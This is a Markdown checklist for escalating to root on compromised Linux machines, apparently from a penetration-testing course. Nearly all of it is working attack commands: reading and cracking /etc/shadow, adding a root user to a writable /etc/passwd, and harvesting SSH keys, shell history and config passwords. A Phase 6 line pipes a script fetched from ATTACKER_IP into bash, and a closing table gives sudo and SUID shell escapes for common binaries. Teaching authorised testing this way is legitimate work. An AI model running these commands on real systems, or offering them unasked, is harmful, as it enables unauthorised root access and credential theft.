# Linux Privilege Escalation Checklist

> Run through this checklist top-to-bottom on every Linux target after getting initial access.

---

## Phase 1: Quick Wins (< 5 minutes)

- [ ] `sudo -l` — check for NOPASSWD entries → [GTFOBins](https://gtfobins.github.io/)
- [ ] `id` — check for docker, lxd, disk, adm groups
- [ ] `cat /etc/passwd | grep ':0:'` — any other UID 0 users?
- [ ] `cat /etc/shadow` — readable? Crack the hashes
- [ ] `ls -la /etc/passwd` — writable? Add a root user
- [ ] `find / -perm -4000 -type f 2>/dev/null` — SUID binaries → GTFOBins
- [ ] `getcap -r / 2>/dev/null` — capabilities (cap_setuid = instant win)

## Phase 2: Cron & Scheduled Tasks (5–10 minutes)

- [ ] `cat /etc/crontab` — check PATH, writable scripts, wildcards
- [ ] `ls -la /etc/cron.*` — writable cron scripts?
- [ ] Run `pspy64` — watch for hidden cron jobs running as root
- [ ] Check systemd timers: `systemctl list-timers --all`

## Phase 3: File & Credential Hunting (10–15 minutes)

- [ ] `find / -name id_rsa 2>/dev/null` — SSH private keys
- [ ] `cat /home/*/.bash_history 2>/dev/null` — commands with passwords
- [ ] `grep -rn 'password\|passwd\|secret' /var/www/ /opt/ /etc/ 2>/dev/null`
- [ ] Check for config files: `.env`, `wp-config.php`, `config.php`, `settings.py`
- [ ] `find / -name "*.bak" -o -name "*.old" -o -name "*.save" 2>/dev/null`
- [ ] Database files: `find / -name "*.db" -o -name "*.sqlite" 2>/dev/null`

## Phase 4: Network & Services (5 minutes)

- [ ] `ss -tlnp` — internal services not exposed externally?
- [ ] `cat /etc/hosts` — other machines / hostnames?
- [ ] `ip route` — other networks reachable?
- [ ] Check for running databases (MySQL, PostgreSQL) — try default creds

## Phase 5: Software & Kernel (5 minutes)

- [ ] `uname -a` — kernel version → search for kernel exploits
- [ ] Check for outdated software with known CVEs
- [ ] `cat /etc/exports` — NFS with no_root_squash?
- [ ] Docker socket: `ls -la /var/run/docker.sock` — writable?

## Phase 6: Automated Scan

- [ ] Run LinPEAS: `curl ATTACKER_IP/linpeas.sh | bash | tee /tmp/lp.txt`
- [ ] Review RED/YELLOW findings in LinPEAS output
- [ ] Run linux-exploit-suggester if nothing else works

---

## Quick Reference: GTFOBins Top Hits

| Binary | Sudo | SUID |
|--------|------|------|
| `find` | `sudo find / -exec /bin/bash \; -quit` | `find / -exec /bin/bash -p \; -quit` |
| `vim` | `sudo vim -c '!bash'` | N/A |
| `python3` | `sudo python3 -c 'import os;os.system("/bin/bash")'` | `python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'` |
| `less` | `sudo less /etc/hosts` → `!bash` | N/A |
| `awk` | `sudo awk 'BEGIN{system("/bin/bash")}'` | N/A |
| `env` | `sudo env /bin/bash` | N/A |
| `cp` | Copy `/etc/passwd` with new root user | Same |
| `base64` | N/A | Read any file: `base64 /etc/shadow \| base64 -d` |
| `nmap` | `sudo nmap --interactive` → `!sh` | Same |

---

**← Back to [15-linux-privilege-escalation/README.md](../README.md)**
